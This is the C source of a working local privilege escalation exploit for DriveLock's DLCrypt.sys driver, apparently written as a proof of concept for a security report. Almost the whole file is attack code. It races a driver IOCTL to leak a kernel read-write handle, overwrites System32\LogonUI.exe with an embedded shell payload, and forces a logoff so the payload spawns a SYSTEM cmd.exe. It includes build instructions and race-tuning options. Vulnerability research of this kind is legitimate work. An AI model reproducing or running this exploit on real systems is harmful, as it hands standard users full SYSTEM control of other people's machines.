/*
 * dlcrypt_lpe.c - DLCrypt.sys (DriveLock 26.2.2.19868) local privilege escalation.
 *
 * Primitive (CRITICAL finding, ../driver-security-report.md):
 *   IOCTL 0x72000 on \\.\DLCrypt runs the container-mount worker as a system
 *   thread INSIDE the caller's process; that worker ZwCreateFile()s any
 *   caller-named path GENERIC_RW from KernelMode with no OBJ_FORCE_ACCESS_CHECK
 *   and no OBJ_KERNEL_HANDLE, so the handle lands in OUR handle table and the
 *   file DACL is never evaluated (confused deputy). Duplicate the handle during
 *   the header-parse/KDF window and it survives the driver's ZwClose ->
 *   persistent GENERIC_RW on any file that is not share-locked.
 *
 * Escalation: replace C:\Windows\System32\LogonUI.exe with spawn_shell.c's
 * payload (default target). LogonUI.exe is NOT mapped while the session is
 * unlocked, so the race can capture a write handle to it despite its
 * TrustedInstaller DACL. Locking the workstation makes Winlogon spawn
 * LogonUI.exe AS SYSTEM in the session's secure desktop -> payload runs as
 * SYSTEM, drops a cmd.exe terminal on winsta0\Default, writes a proof file,
 * and self-restores a working credential UI (see spawn_shell.c).
 *
 * Standard user only. Lab VM only. NOTE: every mount attempt makes the driver
 * rewrite bytes 0x209..0x216 of the target (HIGH finding) - irrelevant here
 * because the whole file is replaced with the payload anyway.
 *
 * Build (x64 targets; same source, i686 compiler for x86 targets):
 *   x86_64-w64-mingw32-gcc -O2 -Wall -municode -o dlcrypt_lpe.exe  dlcrypt_lpe.c
 *   x86_64-w64-mingw32-gcc -O2 -Wall -municode -mwindows -o dlcrypt_shell.exe spawn_shell.c
 * Usage (as the STANDARD user):
 *   dlcrypt_lpe.exe                 replace LogonUI.exe with .\dlcrypt_shell.exe
 *   --shell <payload.exe>           drop-in payload image (default: dlcrypt_shell.exe
 *                                   next to this exe)
 *   --binary <path>                 replace another SYSTEM-launched image instead
 *   --proof <path>                  file the payload must create (tool waits for it;
 *                                   default %PUBLIC%\dlcrypt_lpe_proof.txt; note the
 *                                   stock spawn_shell always writes that path)
 *   --wait <s>                      proof wait budget (default 180)
 *   --no-wait                       replace and exit without waiting
 *                                   (also skips the auto log-off)
 *   --logoff-delay <s>              auto log-off seconds after replacing the
 *                                   image (default 10, 0 = immediately)
 *   --no-logoff                     keep the manual Win+L trigger + proof wait
 *   --racers N --scanners N --rounds N --depth N   race tuning (defaults 2/2/1000/4);
 *   --no-predict / --no-quiesce / --no-diff   disable race-engine enhancements
 *   --nt <\Device\...>              override the NT path used to spot the handle
 */
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <tlhelp32.h>
#include "dlcrypt_race.h"

/* Embedded drop-in payload image. The Makefile generates the header with:
 *   xxd -i spawn_shell.exe > payload.h
 * which defines `spawn_shell_exe[]` and `spawn_shell_exe_len`. The 32-bit
 * build overrides header + symbol names via -D flags (see Makefile). */
#ifndef DLCRYPT_PAYLOAD_HEADER
#define DLCRYPT_PAYLOAD_HEADER "payload.h"
#endif
#include DLCRYPT_PAYLOAD_HEADER
#ifndef DLCRYPT_PAYLOAD_BYTES
#define DLCRYPT_PAYLOAD_BYTES       spawn_shell_exe
#define DLCRYPT_PAYLOAD_BYTES_LEN   spawn_shell_exe_len
#endif

/* ------------------------------------------------------------- file I/O --- */

static BOOL read_file(const WCHAR *path, char **out, size_t *out_len)
{
    HANDLE h = CreateFileW(path, GENERIC_READ, 0, NULL, OPEN_EXISTING, 0, NULL);
    BYTE *b;
    DWORD rd = 0, sz;
    LARGE_INTEGER li;
    if (h == INVALID_HANDLE_VALUE)
        return FALSE;
    if (!GetFileSizeEx(h, &li) || li.QuadPart <= 0 || li.QuadPart > (4ll << 20)) {
        CloseHandle(h);
        return FALSE;
    }
    sz = (DWORD)li.QuadPart;
    b = (BYTE *)malloc(sz + 1);
    if (!b || !ReadFile(h, b, sz, &rd, NULL) || rd != sz) {
        free(b);
        CloseHandle(h);
        return FALSE;
    }
    b[sz] = 0;
    CloseHandle(h);
    *out = (char *)b;
    if (out_len)
        *out_len = sz;
    return TRUE;
}

static BOOL write_via_handle(HANDLE h, const void *data, size_t len)
{
    LARGE_INTEGER zero = { .QuadPart = 0 };
    DWORD wr = 0;
    SetLastError(NO_ERROR);
    if (SetFilePointerEx(h, zero, NULL, FILE_BEGIN) == 0xFFFFFFFF && GetLastError() != NO_ERROR)
        return FALSE;
    if (!WriteFile(h, data, (DWORD)len, &wr, NULL) || wr != (DWORD)len)
        return FALSE;
    return SetEndOfFile(h) && FlushFileBuffers(h);
}

static BOOL save_share_read(const WCHAR *path, const void *data, size_t len)
{
    HANDLE h = CreateFileW(path, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    BOOL ok;
    DWORD wr;
    if (h == INVALID_HANDLE_VALUE)
        return FALSE;
    ok = WriteFile(h, data, (DWORD)len, &wr, NULL) && wr == (DWORD)len;
    CloseHandle(h);
    return ok;
}

static BOOL target_directly_writable(const WCHAR *p)
{
    HANDLE h = CreateFileW(p, GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE)
        return FALSE;
    CloseHandle(h);
    return TRUE;
}

/* ---------------------------------------------------------- proof helper --- */

static WCHAR    g_proof_path[MAX_PATH * 2];
static FILETIME g_proof_baseline;

static void set_default_proof(void)
{
    DWORD n = GetEnvironmentVariableW(L"PUBLIC", g_proof_path, FIELD_SIZE_ARRAY(g_proof_path));
    if (n == 0 || n > FIELD_SIZE_ARRAY(g_proof_path) - 24)
        wcscpy(g_proof_path, L"C:\\Users\\Public");
    else
        g_proof_path[n] = 0;
    wcscat(g_proof_path, L"\\dlcrypt_lpe_proof.txt");
}

static void proof_baseline(void)
{
    HANDLE h = CreateFileW(g_proof_path, FILE_READ_ATTRIBUTES,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
    g_proof_baseline.dwLowDateTime = 0;
    g_proof_baseline.dwHighDateTime = 0;
    if (h != INVALID_HANDLE_VALUE) {
        GetFileTime(h, NULL, NULL, &g_proof_baseline);
        CloseHandle(h);
    }
}

static BOOL proof_ready(void)
{
    BY_HANDLE_FILE_INFORMATION bhfi;
    HANDLE h;
    FILETIME lw;
    BOOL ok = FALSE;
    h = CreateFileW(g_proof_path, FILE_READ_ATTRIBUTES,
                    FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                    NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
    if (h == INVALID_HANDLE_VALUE)
        return FALSE;
    if (GetFileInformationByHandle(h, &bhfi))
        lw = bhfi.ftLastWriteTime;
    else
        lw = g_proof_baseline;
    CloseHandle(h);
    ok = CompareFileTime(&lw, &g_proof_baseline) >= 0;
    return ok;
}

static void print_proof(void)
{
    char *buf = NULL;
    size_t len = 0;
    if (read_file(g_proof_path, &buf, &len) && buf) {
        buf[len < 400 ? len : 400] = 0;
        wprintf(L"[+] proof file (written by the SYSTEM LogonUI replacement):\n    %hs\n",
                buf);
        free(buf);
    }
}

/* -------------------------------------------------------- process check --- */

static BOOL process_running(const WCHAR *exe_name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32W pe;
    BOOL found = FALSE;
    if (snap == INVALID_HANDLE_VALUE)
        return FALSE;
    pe.dwSize = sizeof pe;
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, exe_name) == 0) {
                found = TRUE;
                break;
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return found;
}

/* ------------------------------------------------------- the race wrapper --- */

static HANDLE capture_rw_handle(const WCHAR *dos_target, const RACE_OPTS *opt)
{
    RACE rc;
    SCANNER_ARG sarg[8];
    RACER_ARG rarg[8];
    HANDLE thR[8], thS[8];
    DWORD_PTR affProc = 1, affSys = 1;
    DWORD_PTR scanMask = 1, racerMask = 1;
    int i, nproc = 1, won;

    memset(&rc, 0, sizeof rc);
    race_api_init();
    rc.dev = open_dlcrypt_device(&rc.async_dev);
    if (rc.dev == INVALID_HANDLE_VALUE) {
        wprintf(L"[-] cannot open \\\\.\\DLCrypt (err %lu) - driver not loaded?\n", GetLastError());
        return NULL;
    }
    if (opt->nt_override)
        wcscpy(rc.cmp_nt, opt->nt_override);
    else if (!resolve_nt_path(dos_target, rc.cmp_nt, FIELD_SIZE_ARRAY(rc.cmp_nt))) {
        wprintf(L"[-] cannot resolve NT path of target (err %lu); pass --nt "
                L"<\\Device\\HardDiskVolumeN\\...>\n", GetLastError());
        CloseHandle(rc.dev);
        return NULL;
    }
    wcscpy(rc.driver_path, dos_target);
    if (wcslen(rc.driver_path) > 0x100) {
        wprintf(L"[-] path too long for the mount struct\n");
        CloseHandle(rc.dev);
        return NULL;
    }
    rc.racers   = opt->racers   < 1 ? 1 : (opt->racers   > 8 ? 8 : opt->racers);
    rc.scanners = opt->scanners < 1 ? 1 : (opt->scanners > 8 ? 8 : opt->scanners);
    rc.rounds_per_racer = opt->rounds < 1 ? 1 : opt->rounds;
    rc.depth = !rc.async_dev ? 1
             : (opt->depth < 1 ? 1 : (opt->depth > RACE_MAX_DEPTH ? RACE_MAX_DEPTH : opt->depth));
    rc.predict    = !opt->no_predict;
    rc.quiesce    = !opt->no_quiesce;
    rc.letter_idx = pick_free_letter();

    /* everything that allocates handles in OUR table must happen BEFORE the
     * wedge/snapshot: filler opens, then a 24-slot window is freed = the
     * predicted landing zone for the leaked handle (lowest-free allocation). */
    quiesce_begin(&rc);
    wedge_begin(&rc);
    race_snapshot(&rc);
    if (!opt->no_diff)
        rc.diff_ok = diff_probe(&rc) ? 1 : 0;

    wprintf(L"[*] race: %d racers x %d in-flight mounts, %d scanners, %d rounds/racer,"
            L" predicted slots=%d, table-diff=%d, quiesce=%d, overlapped-dev=%d\n",
            rc.racers, rc.depth, rc.scanners, rc.rounds_per_racer,
            rc.npred, rc.diff_ok, rc.quiesce, rc.async_dev);

    if (GetProcessAffinityMask(GetCurrentProcess(), &affProc, &affSys) && affProc) {
        int b;
        for (b = 0; b < 8 * (int)sizeof affProc; b++)
            if (affProc & ((DWORD_PTR)1 << b))
                nproc++;
        scanMask  = mask_bit(affProc, nproc - 1);            /* scanners: top core */
        racerMask = affProc & ~scanMask;
        if (!racerMask)
            racerMask = affProc;
    }
    SetPriorityClass(GetCurrentProcess(), HIGH_PRIORITY_CLASS);

    for (i = 0; i < rc.scanners; i++) {
        sarg[i].rc = &rc;
        sarg[i].id = i;
        thS[i] = CreateThread(NULL, 1 << 16, race_scanner, &sarg[i], 0, NULL);
        if (thS[i]) {
            SetThreadPriority(thS[i], THREAD_PRIORITY_ABOVE_NORMAL);
            SetThreadAffinityMask(thS[i], scanMask);
        }
    }
    for (i = 0; i < rc.racers; i++) {
        rarg[i].rc = &rc;
        rarg[i].id = i;
        thR[i] = CreateThread(NULL, 1 << 16, race_racer, &rarg[i], 0, NULL);
        if (thR[i])
            SetThreadAffinityMask(thR[i], racerMask);
    }

    WaitForMultipleObjects((DWORD)rc.racers, thR, TRUE, INFINITE);
    InterlockedExchange(&rc.stop, 1);
    for (i = 0; i < rc.scanners; i++)
        if (thS[i])
            WaitForSingleObject(thS[i], 10000);
    for (i = 0; i < rc.racers; i++)
        if (thR[i])
            CloseHandle(thR[i]);
    for (i = 0; i < rc.scanners; i++)
        if (thS[i])
            CloseHandle(thS[i]);
    SetPriorityClass(GetCurrentProcess(), NORMAL_PRIORITY_CLASS);

    wedge_end(&rc);
    quiesce_end(&rc);

    wprintf(L"[*] rounds completed: %ld; driver status:", rc.rounds_done);
    for (i = 0; i < 7; i++)
        if (rc.hist[i])
            wprintf(L" %hs=%ld", hist_name(i), rc.hist[i]);
    wprintf(L"\n");
    if (rc.lat_n)
        wprintf(L"[*] mount issue->complete window: min=%lld avg=%lld max=%lld us\n",
                rc.lat_min, rc.lat_sum / rc.lat_n, rc.lat_max);
    if (rc.hist[0] && !rc.captured)
        wprintf(L"[!] mounts returned SUCCESS - the header parsed and the volume is"
                L" MOUNTED (handle held by the driver); restore the backup, rerun, or"
                L" pick a target whose first 64 KiB cannot look like a valid container.\n");

    won = rc.captured;
    CloseHandle(rc.dev);
    free(rc.diff_buf);
    return won ? rc.h_won : NULL;
}


/* ------------------------------------------------------------------ main --- */

/* Log this session off so Winlogon brings up the logon UI, which spawns the
 * replaced LogonUI.exe as SYSTEM. THIS PROCESS DIES WITH THE SESSION - all
 * guidance must be printed BEFORE calling this. The interactive (console)
 * user may ExitWindowsEx(EWX_LOGOFF) their own session without privileges;
 * fall back to shutdown.exe /l /f (force-closes session apps). */
static void trigger_logoff(int delay_s)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    int t;

    wprintf(L"\n[*] AUTO-TRIGGER: logging this session off - the welcome screen\n"
            L"    runs the replaced LogonUI.exe AS SYSTEM. Expect:\n"
            L"      - proof file ALREADY written while the logon prompt is up,\n"
            L"      - a SYSTEM terminal on the desktop once you log back on\n"
            L"        (the credential UI is relaunched from the backup by the\n"
            L"        payload itself, so signing in works normally).\n"
            L"    Reconnect first if you are on RDP. This tool exits with the\n"
            L"    session - nothing to do here anymore.\n");
    wprintf(L"[*] logging off in %d s (Ctrl+C now keeps the session alive):\n    ",
            delay_s);
    fflush(stdout);
    for (t = delay_s; t > 0; t--) {
        Sleep(1000);
        wprintf(L"%d ", t);
        fflush(stdout);
    }
    wprintf(L"\n[*] ExitWindowsEx(EWX_LOGOFF, 0) ...\n");
    fflush(stdout);
    if (ExitWindowsEx(EWX_LOGOFF, 0)) {
        Sleep(5000);                       /* let session teardown take us     */
        return;
    }
    wprintf(L"[!] ExitWindowsEx failed (err %lu); fallback: shutdown /l /f /t 0\n",
            GetLastError());
    memset(&si, 0, sizeof si);
    si.cb = sizeof si;
    if (CreateProcessW(L"shutdown.exe", L"shutdown /l /f /t 0", NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } else {
        wprintf(L"[-] could not initiate logoff (err %lu) - log off manually.\n",
                GetLastError());
    }
}

static void usage(const WCHAR *argv0)
{
    wprintf(L"dlcrypt_lpe - DriveLock DLCrypt.sys handle-leak LPE (lab use only)\n"
            L"usage: %ls [options]\n"
            L"  --binary <path>   image to replace (default %%WINDIR%%\\System32\\LogonUI.exe)\n"
            L"  --shell  <path>   payload image to use instead of the embedded one\n"
            L"  --proof  <path>   proof file to wait for (default %%PUBLIC%%\\dlcrypt_lpe_proof.txt;\n"
            L"                    the stock spawn_shell always writes that default)\n"
            L"  --wait <s>        wait budget (180)   --no-wait    replace and exit\n"
            L"  --logoff-delay <s>  auto log-off after replace (default 10, 0 = now)\n"
            L"  --no-logoff       keep manual Win+L trigger + proof wait\n"
            L"  --racers/--scanners/--rounds/--depth N  race tuning (2/2/1000/4 in-flight)\n"
            L"  --no-predict --no-quiesce --no-diff     disable race enhancements\n"
            L"  --nt <\\Device\\...>  override handle-spotting NT path\n", argv0);
}

int wmain(int argc, WCHAR **argv)
{
    RACE_OPTS ro = { 2, 2, 1000, 4, 0, 0, 0, NULL };
    int i, no_wait = 0, wait_s = 180, logoff = 1, logoff_delay = 10;
    WCHAR binary[MAX_PATH * 2], shell[MAX_PATH * 2], bak_public[MAX_PATH * 2], bak_temp[MAX_PATH * 2];
    const WCHAR *base;
    const unsigned char *payload = NULL;
    char *orig = NULL;
    size_t plen = 0, olen = 0;
    HANDLE h;
    BOOL is_logonui;

    binary[0] = shell[0] = 0;
    for (i = 1; i < argc; i++) {
        const WCHAR *a = argv[i];
        if (!wcscmp(a, L"--binary") && i + 1 < argc)
            wcscpy(binary, argv[++i]);
        else if (!wcscmp(a, L"--shell") && i + 1 < argc)
            wcscpy(shell, argv[++i]);
        else if (!wcscmp(a, L"--proof") && i + 1 < argc) {
            if (wcslen(argv[i + 1]) >= FIELD_SIZE_ARRAY(g_proof_path)) {
                wprintf(L"[-] --proof path too long\n");
                return 1;
            }
            wcscpy(g_proof_path, argv[++i]);
        } else if (!wcscmp(a, L"--nt") && i + 1 < argc)
            ro.nt_override = argv[++i];
        else if (!wcscmp(a, L"--wait") && i + 1 < argc)
            wait_s = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--racers") && i + 1 < argc)
            ro.racers = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--scanners") && i + 1 < argc)
            ro.scanners = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--rounds") && i + 1 < argc)
            ro.rounds = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--depth") && i + 1 < argc)
            ro.depth = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--no-predict"))
            ro.no_predict = 1;
        else if (!wcscmp(a, L"--no-quiesce"))
            ro.no_quiesce = 1;
        else if (!wcscmp(a, L"--no-diff"))
            ro.no_diff = 1;
        else if (!wcscmp(a, L"--logoff-delay") && i + 1 < argc)
            logoff_delay = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--no-logoff"))
            logoff = 0;
        else if (!wcscmp(a, L"--no-wait"))
            no_wait = 1;
        else { usage(argv[0]); return 1; }
    }
    if (ro.racers < 1)   ro.racers = 1;
    if (ro.racers > 16)  ro.racers = 16;
    if (ro.scanners < 1) ro.scanners = 1;
    if (ro.scanners > 16) ro.scanners = 16;
    if (ro.rounds < 1)   ro.rounds = 1;
    if (logoff_delay < 0) logoff_delay = 0;

    /* defaults */
    if (!binary[0]) {
        DWORD n = GetEnvironmentVariableW(L"WINDIR", binary, FIELD_SIZE_ARRAY(binary));
        if (n == 0 || n > FIELD_SIZE_ARRAY(binary) - 24)
            wcscpy(binary, L"C:\\Windows");
        else
            binary[n] = 0;
        wcscat(binary, L"\\System32\\LogonUI.exe");
    }
    if (!g_proof_path[0])
        set_default_proof();

    base = wcsrchr(binary, L'\\');
    base = base ? base + 1 : binary;
    is_logonui = _wcsicmp(base, L"logonui.exe") == 0;

    wprintf(L"[*] target image : %ls\n", binary);
    wprintf(L"[*] proof file   : %ls\n", g_proof_path);

    if (shell[0]) {
        char *tmp = NULL;
        if (!read_file(shell, &tmp, &plen)) {
            wprintf(L"[-] cannot read payload %ls\n", shell);
            return 1;
        }
        payload = (const unsigned char *)tmp;
        wprintf(L"[*] payload      : %ls (%zu bytes, from file)\n", shell, plen);
    } else {
        payload = DLCRYPT_PAYLOAD_BYTES;
        plen = (size_t)DLCRYPT_PAYLOAD_BYTES_LEN;
        wprintf(L"[*] payload      : embedded spawn_shell.exe (%zu bytes)\n", plen);
    }
    if (plen < 1024 || payload[0] != 'M' || payload[1] != 'Z') {
        wprintf(L"[-] payload is not a PE image (%zu bytes)\n", plen);
        return 1;
    }
    if (!read_file(binary, &orig, &olen)) {
        wprintf(L"[-] cannot read target (err %lu)\n", GetLastError());
        return 1;
    }

    /* keep the original bytes where SYSTEM can reach them (spawn_shell self-restore
     * and manual recovery both use this) */
    {
        WCHAR pub[MAX_PATH];
        DWORD n = GetEnvironmentVariableW(L"PUBLIC", pub, FIELD_SIZE_ARRAY(pub));
        if (n == 0 || n > FIELD_SIZE_ARRAY(pub) - 32)
            wcscpy(pub, L"C:\\Users\\Public");
        else
            pub[n] = 0;
        wcscpy(bak_public, pub);
        wcscat(bak_public, L"\\dlcrypt_");
        wcscat(bak_public, base);
        wcscat(bak_public, L".bak");
        wcscpy(bak_temp, bak_public);          /* TEMP copy for the user too */
        n = GetTempPathW(FIELD_SIZE_ARRAY(bak_temp), bak_temp);
        if (n && n <= FIELD_SIZE_ARRAY(bak_temp) - 32) {
            bak_temp[n] = 0;
            wcscat(bak_temp, L"dlcrypt_");
            wcscat(bak_temp, base);
            wcscat(bak_temp, L".bak");
        } else
            bak_temp[0] = 0;
    }
    if (!save_share_read(bak_public, orig, olen))
        wprintf(L"[!] could not save backup to %ls\n", bak_public);
    else
        wprintf(L"[+] original saved: %ls%s%ls\n", bak_public,
                bak_temp[0] ? L" and " : L"", bak_temp[0] ? bak_temp : L"");
    free(orig);

    if (target_directly_writable(binary)) {
        wprintf(L"[!] target is already directly writable - this machine is not a\n"
                L"    clean lab state (already elevated or weak DACL); aborting\n");
        return 1;
    }
    if (is_logonui && process_running(L"logonui.exe")) {
        wprintf(L"[!] LogonUI.exe is RUNNING right now (session locked?) - the race\n"
                L"    will fail with SHARING_VIOLATION until its image is unmapped.\n"
                L"    Unlock the session and run again.\n");
        return 1;
    }

    proof_baseline();
    wprintf(L"[*] capturing RW handle...\n");
    h = capture_rw_handle(binary, &ro);
    if (!h)
        return 2;
    wprintf(L"[+] captured persistent RW handle (%p), writable=%d\n",
            (void *)h, handle_is_writable(h));

    if (!write_via_handle(h, payload, plen)) {
        wprintf(L"[-] replacing the image failed (err %lu)\n", GetLastError());
        CloseHandle(h);
        return 2;
    }
    {   /* verify through the same handle */
        LARGE_INTEGER sz;
        BYTE head[2] = { 0, 0 };
        LARGE_INTEGER zero = { .QuadPart = 0 };
        DWORD rd = 0;
        BOOL size_ok = GetFileSizeEx(h, &sz) && sz.QuadPart == (LONGLONG)plen;
        SetFilePointerEx(h, zero, NULL, FILE_BEGIN);
        ReadFile(h, head, 2, &rd, NULL);
        if (!size_ok || rd != 2 || head[0] != 'M' || head[1] != 'Z') {
            wprintf(L"[!] verification mismatch - image may not be fully replaced\n");
            CloseHandle(h);
            return 2;
        }
    }
    CloseHandle(h);
    wprintf(L"[+] %ls replaced with the payload (%zu bytes)\n", binary, plen);

    if (is_logonui && logoff && !no_wait) {
        /* Everything the lab user still needs MUST print before the log-off:
         * this process is killed together with the session it triggers. */
        wprintf(L"\n[*] TRIGGER: automatic - this session will be LOGGED OFF so\n"
                L"    Winlogon spawns the replaced LogonUI.exe AS SYSTEM.\n"
                L"    Proof file will appear at \"%ls\" while the logon prompt is\n"
                L"    up; sign back in and a SYSTEM cmd.exe waits on the desktop\n"
                L"    (the payload relaunches the real credential UI itself).\n"
                L"    From that shell, clean up when done:\n"
                L"      copy /y \"%ls\" \"%ls\"\n"
                L"      del \"C:\\Windows\\System32\\LogonUI.exe.dlcrypt_orig\"\n",
                g_proof_path, bak_public, binary);
        trigger_logoff(logoff_delay);
        return 0;
    }
    if (is_logonui) {
        wprintf(L"\n[*] TRIGGER: lock the workstation now (Win+L, or start menu -> Lock).\n"
                L"    (--no-logoff/--no-wait: no automatic log-off.)\n"
                L"    Winlogon spawns the replaced LogonUI.exe AS SYSTEM; the payload:\n"
                L"      - writes the proof file,\n"
                L"      - spawns cmd.exe (SYSTEM) on winsta0\\\\Winlogon (at the lock\n"
                L"        screen) and winsta0\\\\Default (after unlock),\n"
                L"      - restores a working credential prompt from the backup, so unlock normally.\n");
    } else {
        wprintf(L"\n[*] TRIGGER: make SYSTEM start %ls (its normal launch path).\n", binary);
    }

    if (no_wait) {
        wprintf(L"[*] --no-wait: leaving now. Proof: dir \"%ls\"\n", g_proof_path);
        return 0;
    }
    wprintf(L"[*] waiting up to %d s for the proof file ...\n", wait_s);
    for (i = 0; i < wait_s; i++) {
        if (proof_ready())
            break;
        Sleep(1000);
    }
    if (!proof_ready()) {
        wprintf(L"[-] no proof yet - did the trigger run? Is the driver still loaded?\n");
        return 2;
    }
    print_proof();
    wprintf(L"[+] ================= LOCAL PRIVILEGE ESCALATION PROVEN ================\n");
    wprintf(L"[+] a standard user's payload ran as SYSTEM via the replaced LogonUI.exe\n");
    if (is_logonui) {
        wprintf(L"[+] after unlocking you should have a SYSTEM cmd.exe on your desktop;\n"
                L"    finish the cleanup from it:\n"
                L"      copy /y \"%ls\" \"%ls\"\n"
                L"      del \"%ls\"\n", bak_public, binary,
                L"C:\\Windows\\System32\\LogonUI.exe.dlcrypt_orig");
    }

    return 0;
}
